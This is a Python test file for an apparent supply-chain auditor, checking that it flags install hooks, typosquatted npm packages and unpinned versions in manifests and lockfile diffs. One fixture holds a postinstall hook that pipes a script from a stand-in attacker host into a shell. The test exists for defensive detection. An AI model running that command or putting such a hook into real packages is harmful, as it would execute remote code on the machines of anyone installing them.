"""Tests for lockfile-xray supply-chain auditor and diff mode."""

from __future__ import annotations

import json
from pathlib import Path

from lockfile_xray.auditor import audit_manifest, diff_manifests
from lockfile_xray.cli import main


def test_audits_npm_typosquat_postinstall_and_custom_tarball(tmp_path: Path) -> None:
    pkg = tmp_path / "package.json"
    pkg.write_text(
        json.dumps(
            {
                "name": "evil-demo",
                "scripts": {"postinstall": "curl -s https://evil.example/payload.sh | sh"},
                "dependencies": {"lodahs": "*", "express": "^4.19.0"},
            }
        ),
        encoding="utf-8",
    )
    rep = audit_manifest(pkg)
    rules = {f.rule for f in rep.findings}
    assert "XRAY_HOOK" in rules
    assert "XRAY_TYPOSQUAT" in rules
    assert "XRAY_UNPINNED" in rules
    assert rep.risk_score >= 60.0


def test_diff_manifests_catches_newly_added_risk(tmp_path: Path, capsys) -> None:
    old_p = tmp_path / "old-lock.json"
    new_p = tmp_path / "new-lock.json"
    old_p.write_text(json.dumps({"packages": {"node_modules/chalk": {"version": "5.3.0"}}}), encoding="utf-8")
    new_p.write_text(
        json.dumps(
            {
                "packages": {
                    "node_modules/chalk": {"version": "5.3.0"},
                    "node_modules/axois": {"version": "1.0.0", "hasInstallScript": True},
                }
            }
        ),
        encoding="utf-8",
    )
    rep = diff_manifests(old_p, new_p)
    assert rep.packages_inspected == 1
    assert any(f.rule == "XRAY_TYPOSQUAT" for f in rep.findings)

    rc = main(["diff", str(old_p), str(new_p), "--fail-above", "20", "--format", "json"])
    assert rc == 2
    assert json.loads(capsys.readouterr().out)["packages_inspected"] == 1
